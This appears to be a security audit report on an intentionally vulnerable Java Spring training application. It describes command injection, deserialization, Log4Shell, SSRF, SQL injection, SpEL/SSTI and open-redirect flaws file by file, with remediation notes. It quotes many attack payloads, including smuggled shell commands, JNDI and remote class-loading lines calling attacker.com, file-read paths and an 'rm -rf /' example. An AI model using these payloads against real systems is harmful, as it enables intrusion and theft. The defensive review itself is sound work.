
## src/main/java/org/joychou/RMI/Server.java

_No vulnerabilities found._

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via user-controlled `filepath`
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a command string executed by `sh -c`. Even though `ProcessBuilder` is used, the third element is interpreted by the shell, so shell metacharacters in `filepath` allow arbitrary command execution. As documented in the code comment, a request like `/codeinject?filepath=/tmp;cat /etc/passwd` executes `cat /etc/passwd` (or any other command) on the server with the privileges of the application, leading to full system compromise. The command output is even returned in the HTTP response.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The attacker-supplied `Host` HTTP header is concatenated into a shell command executed via `sh -c` with no validation or sanitization. An attacker sends a request to `/codeinject/host` with a header such as `Host: hacked by joychou;cat /etc/passwd` (or any header value containing shell metacharacters), causing arbitrary command execution on the server. Since HTTP headers are fully attacker-controlled, this is a trivially exploitable pre-authentication remote code execution vector; the command output is reflected back in the response.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Misconfiguration: Arbitrary Origin Reflection with Credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28-29`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint unconditionally copies the attacker-controlled `Origin` request header into the `Access-Control-Allow-Origin` response header and enables `Access-Control-Allow-Credentials: true`. Any malicious website can therefore issue a cross-origin request (with `withCredentials: true`) to `/cors/vuln/origin` and read the response body in the browser, because the browser will see the attacker's own origin echoed back as the allowed origin. This fully defeats the Same-Origin Policy for this endpoint: if a victim is authenticated (cookies are sent), the attacker's page can read the authenticated response data, enabling data theft from the victim's session.

### [MEDIUM] CORS Misconfiguration: Wildcard Access-Control-Allow-Origin on Data-Returning Endpoint
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/setHeader")
public String vuls2(HttpServletResponse response) {
    // 后端设置Access-Control-Allow-Origin为*的情况下，跨域的时候前端如果设置withCredentials为true会异常
    response.setHeader("Access-Control-Allow-Origin", "*");
    return info;
}
```
- **Explanation**: The endpoint returns a `Access-Control-Allow-Origin: *` header, which explicitly authorizes any website on the internet to read the endpoint's response via JavaScript, without any origin restriction. Although the wildcard prevents cookie-based credential leakage (browsers reject `*` combined with `withCredentials`), the endpoint's response body is made readable cross-origin to any origin. If the returned data were ever changed to be user-specific (this is the pattern the endpoint demonstrates), it would be directly exfiltratable by any malicious page. As it stands, it is a permissive CORS configuration that exposes the response contents to arbitrary third-party origins.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie leads to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The value of the `rememberMe` cookie is fully attacker-controlled and is passed directly to a native `ObjectInputStream.readObject()` with no class filtering. Any class on the application classpath that can be abused as a deserialization gadget (e.g., Commons-Collections `InvokerTransformer` chains, as noted in the class's own comment) can be used to build a ysoserial payload. An attacker sends a single crafted Base64-encoded cookie to `/deserialize/rememberMe/vuln` and achieves unauthenticated remote code execution on the server.

### [CRITICAL] Polymorphic deserialization via Jackson `enableDefaultTyping` on user input leads to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-93`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` allows the JSON input to specify arbitrary classes for instantiation via `@class`/`["fully.qualified.ClassName", {...}]` constructs, and the target type is `Object.class`, so there is no type restriction at all. The `payload` parameter comes straight from the HTTP request. An attacker can supply a payload targeting Jackson deserialization gadgets available on the classpath (e.g., JNDI-based gadgets such as `JndiRealmFactory`, hinted at in the comment on line 87) to trigger remote class loading/JNDI lookup and achieve unauthenticated remote code execution via `/deserialize/jackson`.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure Deserialization via Fastjson autotype on user-controlled JSON
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    ...
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
```
- **Explanation**: The raw POST body supplied by an unauthenticated attacker is passed directly to `JSON.parseObject()`. Fastjson's `parseObject` instantiates Java classes named in the `@type` field (autotype) when the bundled fastjson version is vulnerable (<= 1.2.47 and related bypass ranges, or when autotype is enabled by configuration). An attacker can supply a crafted `@type` gadget such as the `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` payload literally embedded in the file's own `main()` method (lines 31–33), achieving unauthenticated remote code execution on the server. The presence of that working TemplatesImpl/`Runtime.exec` exploit payload in the same file confirms the intended gadget chain. Impact: full server compromise. Fix: upgrade fastjson to a patched version, keep autotype disabled, and never parse untrusted input with type-resolution features.

### [LOW] Reflection of internal exception details to the client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: Any exception raised while parsing attacker-supplied JSON (including the raw `@type` class name, internal stack-derived class names, and library internals) is returned verbatim in the HTTP response. An attacker can use this to fingerprint the exact fastjson version and probe which gadget classes are loadable, facilitating exploitation of the deserialization flaw above. Return a generic error message and log the exception server-side instead.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Unrestricted path traversal via attacker-controlled filename in `singleFileUpload`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully controlled by the client (multipart `filename` header) and is concatenated to `/tmp/` without any sanitization or use of `Paths.get(UPLOADED_FOLDER).resolve(name).normalize()`. An attacker submits a multipart request with `filename="../../opt/tomcat/webapps/ROOT/shell.jsp"` (or any path) and arbitrary content. `Files.write` resolves the `..` sequences and writes attacker-controlled bytes to any file the application process can access. Impact: arbitrary file write, which commonly escalates to remote code execution (overwriting JSPs, cron files, `authorized_keys`, configuration files, or existing application jars/classes).

### [MEDIUM] Path traversal via attacker-controlled filename in `uploadPicture`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The same traversal flaw exists here. Although the suffix whitelist and image-content check are applied, the filename itself is never normalized: a request with `filename="../../opt/tomcat/webapps/ROOT/images/../../evil.jpg"` (any number of `..` components as long as the name ends in `.jpg`/`.png`/etc.) passes validation and writes a valid, attacker-crafted image file to an arbitrary filesystem location. This enables arbitrary file overwrite within the process's privileges (e.g., replacing trusted static images with attacker content for cache poisoning, or overwriting files whose content is later parsed). The validation also checks the suffix derived from `fileName.substring(fileName.lastIndexOf("."))`, which still contains the traversal sequences, so traversal components are never rejected.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] Authentication cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The `USER_COOKIE` cookie carries the JWT used for session/identity purposes, but only the `Secure` flag is set — `HttpOnly` is missing (and no `SameSite` attribute is configured). Because the cookie is readable from JavaScript via `document.cookie`, any XSS vulnerability elsewhere in the application (or in any script running on the same origin) allows an attacker to exfiltrate the JWT and replay it for up to 24 hours to impersonate the victim, defeating any server-side session invalidation. Fix by setting `cookie.setHttpOnly(true)` and a restrictive `SameSite` attribute.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — JNDI lookup injection via user-controlled input logged by Log4j (CVE-2021-44228)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-supplied `token` request parameter is passed directly to the Log4j 2 logger. If a vulnerable version of Log4j 2 (< 2.15.0) is on the classpath, Log4j's message lookup feature resolves `${...}` expressions in logged strings. An attacker sends a request such as `GET /log4j?token=${jndi:ldap://attacker.com/Exploit}` and the application performs an outbound JNDI/LDAP lookup to the attacker-controlled server, loading and executing attacker-supplied Java classes. This results in unauthenticated Remote Code Execution (RCE) on the server, as demonstrated by the JNDI exploit URL embedded in the code's own comment (`${jndi:ldap://127.0.0.1:1389/0iun75}`). Remediation: upgrade Log4j to 2.17.1+ (or 2.15+ for the initial CVE-2021-44228 fix), or set `log4j2.formatMsgNoLookups=true` / remove the JndiLookup class as a mitigation.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Arbitrary File Read via Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```java
/**
 * http://localhost:8080/path_traversal/vul?filepath=../../../../../etc/passwd
 */
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
```java
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `/path_traversal/vul` endpoint takes an attacker-controlled `filepath` request parameter and passes it directly, with no validation or sanitization, to `new File(imgFile)` / `Files.readAllBytes(Paths.get(imgFile))`. An attacker can supply an absolute path (e.g., `filepath=/etc/passwd`) or a relative traversal sequence (e.g., `filepath=../../../../../etc/passwd`) to read arbitrary files readable by the application user. The file contents are returned Base64-encoded in the HTTP response, giving the attacker a direct exfiltration channel for sensitive files such as `/etc/shadow` (if readable), application configuration files containing database credentials, hardcoded secrets, or private keys. This is a complete loss of confidentiality on the host and can lead to full server compromise if credential-bearing files are retrieved.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22-26`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint passes attacker-controlled request body data directly into the QLExpress script engine without any sandboxing (`QLExpressRunStrategy` is never enabled). QLExpress is a fully scriptable expression language with access to Java classes, so an attacker can execute arbitrary code, e.g. loading a class from an attacker-hosted remote URL as shown in the code's own comment:
```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Evil').newInstance();
```
This yields unauthenticated remote code execution on the server (and additionally SSRF via the remote class load), leading to full server compromise.

### [HIGH] Sandbox bypass in "secured" endpoint leading to RCE
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:33-40`
- **CWE**: CWE-693 (Protection Mechanism Failure) / CWE-94
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
ExpressRunner runner = new ExpressRunner();
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/sec` endpoint attempts to sandbox the engine, but the protection is incomplete. `setForbidInvokeSecurityRiskMethods(true)` only blocks a hardcoded blacklist of dangerous classes (e.g. `java.lang.Runtime`, `java.lang.ProcessBuilder`, `java.lang.System.exit`, reflection), and `addSecureMethod` only restricts methods on the explicitly registered `String` class. Any other class not on the blacklist remains callable, so the exact `URLClassLoader` payload used against `/vuln1` still works on `/sec`:
```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Evil').newInstance();
```
An attacker can therefore bypass the security controls and achieve unauthenticated remote code execution, making the "secured" endpoint no safer than the vulnerable one.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation or sanitization. Any unauthenticated attacker can send `GET /rce/runtime/exec?cmd=id` (or any arbitrary command, e.g. spawning a reverse shell) and the command is executed with the privileges of the application server. The command output is even returned in the HTTP response, giving the attacker full interactive command execution.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The attacker-controlled `cmd` parameter is passed as the command string to `/bin/sh -c`, so shell metacharacters are fully interpreted (`?cmd=whoami; cat /etc/passwd`). This results in unauthenticated remote code execution; the command output is returned in the response body.

### [CRITICAL] Remote Code Execution via Attacker-Controlled Script Loading in Nashorn JS Engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94 (Improper Control of Code Generation) / CWE-915
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is interpolated into a `load("<url>")` JavaScript statement that is evaluated with `engine.eval()`. Nashorn has full access to Java classes, so an attacker hosting a malicious JS file (e.g. `var x=java.lang.Runtime.getRuntime().exec("...")`) can have it fetched and executed server-side by requesting `/rce/jscmd?jsurl=http://attacker.com/evil.js`, achieving unauthenticated RCE. Additionally, breaking out of the string quote allows arbitrary JS to be evaluated directly.

### [CRITICAL] Unsafe YAML Deserialization Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: SnakeYAML's default constructor allows instantiating arbitrary Java classes via global tags (`!!javax.script.ScriptEngineManager` with a `URLClassLoader` loading a remote JAR — the well-known yaml-payload gadget). An attacker sends a crafted YAML payload to `/rce/vuln/yarm?content=...`, causing the server to load and execute attacker-controlled code from a remote JAR, yielding unauthenticated remote code execution. (Note the `/sec/yarm` endpoint using `SafeConstructor` is the mitigated counterpart and is not vulnerable.)

### [CRITICAL] Arbitrary Groovy Script Execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is passed directly to `GroovyShell.evaluate()`, which executes arbitrary Groovy code with full access to the Java runtime (e.g. `"open -a Calculator".execute()` or `("rm -rf /").execute()`). An unauthenticated attacker sending `GET /rce/groovy?content=<groovy code>` achieves complete remote code execution on the server.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in raw JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The HTTP parameter `username` from `/sqli/jdbc/vuln` is concatenated directly into a SQL statement executed with a raw `Statement`. An attacker can supply e.g. `' OR '1'='1` to bypass the WHERE clause and dump all user rows (including password hashes), or use `'; <statement>; --` / UNION-based payloads depending on driver configuration to extract arbitrary data from the database.

### [CRITICAL] SQL Injection despite use of PreparedStatement (query built by concatenation)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the user-controlled `username` parameter is concatenated into the SQL string *before* it is prepared, so no parameterization occurs. The endpoint `/sqli/jdbc/ps/vuln?username=joychou' or 'a'='a` allows authentication-bypass style boolean injection and, via UNION/stacked or error-based techniques depending on the database, arbitrary data extraction. This is a classic example of security misuse — `PreparedStatement` only helps when `?` placeholders are used.

### [HIGH] SQL Injection through MyBatis `${}` interpolation (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw request parameter is passed to the MyBatis mapper `findByUserNameVuln01`. As documented in the code comment, the mapper uses `${}` string substitution (`select * from users where username = 'joychou' or '1'='1'`), so an attacker can inject arbitrary SQL conditions and, via UNION SELECT, extract arbitrary table data through `/sqli/mybatis/vuln01`.

### [HIGH] SQL Injection through MyBatis `${}` interpolation in LIKE clause (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The mapper `findByUserNameVuln02` interpolates the parameter with `${}` inside a LIKE clause (`like '%joychou' or '1'='1%'`), which does not neutralize the quote-escape problem. An attacker can break out of the quoted LIKE value via `/sqli/mybatis/vuln02` and inject additional SQL to return all rows or extract arbitrary data.

### [HIGH] SQL Injection in ORDER BY clause via unvalidated sort parameter (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause with `${}` (per the code comment: `select * from users order by id desc--`). Since bind parameters (`?`) cannot be used for column identifiers, this requires an allowlist; none is applied here. An attacker can inject arbitrary SQL after `ORDER BY` (e.g. `?sort=id desc--`) and, using UNION SELECT or boolean/error-based techniques in the ORDER BY position, extract arbitrary database contents.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF with arbitrary protocol support (file:// read) via `/ssrf/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The user-supplied `url` parameter is passed directly to `HttpUtils.URLConnection()` with no protocol whitelist, host validation, or SSRF hook. Since `URLConnection` supports `file`, `ftp`, `jar`, `netdoc` in addition to http/https and follows redirects by default, an attacker can read arbitrary local files (`?url=file:///etc/passwd`, `?url=file:///C:/Windows/win.ini`), access internal services (cloud metadata endpoints like `http://169.254.169.254/`), and reach hosts inside the internal network. The response body is returned to the attacker, making this a fully exploitable SSRF with information disclosure.

### [HIGH] SSRF via `/ssrf/HttpURLConnection/vuln` with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The attacker-controlled URL is fetched server-side with no scheme or destination checks and redirects followed by default. An attacker can pivot into the internal network, scan internal hosts/ports, and interact with internal-only services, with the response body reflected back in the HTTP response.

### [HIGH] SSRF and arbitrary file read via `/ssrf/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    int length;
    byte[] bytes = new byte[1024];
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
    while ((length = inputStream.read(bytes)) > 0) {
        outputStream.write(bytes, 0, length);
    }
```
- **Explanation**: `new URL(url).openStream()` is called on attacker input with no SSRF protection. The `file` protocol is supported, so `?url=file:///etc/passwd` streams the server's local files straight into the attacker's HTTP response; internal HTTP endpoints (e.g., cloud metadata at `http://169.254.169.254/latest/meta-data/`) can likewise be exfiltrated. The streamed content is returned verbatim, giving a direct read primitive.

### [HIGH] SSRF via `/ssrf/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The attacker-controlled `url` is passed to the Apache HttpClient without any validation, hook, or redirect restriction. Redirects are followed by default, so even a scheme check would be bypassable via an external redirect to `file://` or internal addresses. An attacker can query internal services and read their responses.

### [HIGH] SSRF via `/ssrf/hutool/vuln` with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get(url)` fetches the attacker-supplied URL server-side with no protocol, host, or IP checks. This allows requests to internal network services and cloud metadata endpoints, with the response body returned to the attacker, enabling data exfiltration from the internal network.

### [HIGH] DNS rebinding enabled by disabling DNS cache, bypassing SSRF check in `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: Although the code calls `SecurityUtil.checkSSRFWithoutRedirect(url)`, it deliberately sets the DNS cache TTL to `0` before the check. In a classic DNS rebinding attack, the attacker makes a hostname resolve to a legitimate public IP during the validation check (TOCTOU), and then to `127.0.0.1` or an internal IP at the time `HttpUtil.get()` performs the actual request. Because caching is disabled, the two lookups return different answers, so the validation is bypassed and the server fetches attacker-chosen internal targets. Since this is a global JVM-level property change, it also weakens DNS-based SSRF defenses for concurrent requests in other endpoints.

### [MEDIUM] SSRF via `/ssrf/restTemplate/vuln1` and `/ssrf/restTemplate/vuln2` without destination validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
...
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints (explicitly marked `vuln`) forward the attacker-controlled `url` to server-side HTTP requests without validating the scheme or destination. `vuln2` follows redirects by default, allowing bypass of any host restriction via an external redirect; `vuln1` merely blocks redirects but still allows direct requests to internal addresses such as `http://169.254.169.254/` or internal service ports. Responses are returned to the attacker, enabling internal network reconnaissance and metadata credential theft.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution via Velocity.evaluate
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is bound directly from user input (Spring binds the unannotated `String template` argument to the `template` query parameter) and is passed as the template source to `Velocity.evaluate`. Velocity directives allow reflection, so an attacker can execute arbitrary code, e.g. the payload documented in the code's own comment:

```
/ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22)...
```

which resolves to `$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("<command>")`, giving unauthenticated remote code execution on the server. The impact is full server compromise (command execution, data exfiltration, lateral movement). The fix, as noted in the code comment, is to never pass user-controlled input as a template to `Velocity.evaluate` (or to use a sandboxed/secure Velocity configuration that blocks method reflection).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:24-28`
- **CWE**: CWE-917 (Expression Language Injection) / CWE-95 (Eval Injection)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The attacker-controlled request parameter `value` is parsed and evaluated directly with `SpelExpressionParser` using the default (fully privileged) evaluation context. An attacker can send a request such as `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec("calc")` — or use `new java.lang.ProcessBuilder(...)` / reference Spring beans via `@...@` — to execute arbitrary operating-system commands on the server, resulting in full remote code execution and server compromise.

### [CRITICAL] SpEL Template Injection with StandardEvaluationContext leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:35-42`
- **CWE**: CWE-917 (Expression Language Injection) / CWE-95 (Eval Injection)
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: Although a `TemplateParserContext` is used, the evaluation context is a `StandardEvaluationContext`, which grants full SpEL capabilities including type references, constructors, and method invocation. An attacker wraps arbitrary expressions in the template delimiters and sends e.g. `value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` to `POST /spel/vuln2`, achieving arbitrary command execution on the server. The fix pattern is already present in the `spel_sec` endpoint at line 49, which uses `SimpleEvaluationContext.forReadOnlyDataBinding()`; `vuln2` should use the same restricted context (or better, not evaluate user input at all).

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring "redirect:" prefix with attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any validation or whitelist check. A request such as `/urlRedirect/redirect?url=https://evil.example.com/phish` causes Spring to issue a 302 redirect to the attacker-controlled site. An attacker can abuse this in phishing campaigns (the victim initially sees the trusted application's domain) or to bypass SSRF filters that trust the application's domain. The class even contains a secure variant (`/sendRedirect/sec`) using `SecurityUtil.checkURL`, but this endpoint performs no such check.

### [HIGH] Open Redirect via attacker-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```java
public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
    response.setHeader("Location", url);
}
```
- **Explanation**: The user-supplied `url` parameter is placed directly into the HTTP `Location` header of a 301 response with no validation. Requesting `/urlRedirect/setHeader?url=https://evil.example.com` makes the server issue a permanent redirect to an arbitrary external site. Because the status is 301, browsers and HTTP clients (and search engines) may cache the redirect, amplifying the impact of phishing campaigns hosted under the trusted application's URL.

### [HIGH] Open Redirect via response.sendRedirect with unvalidated user input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
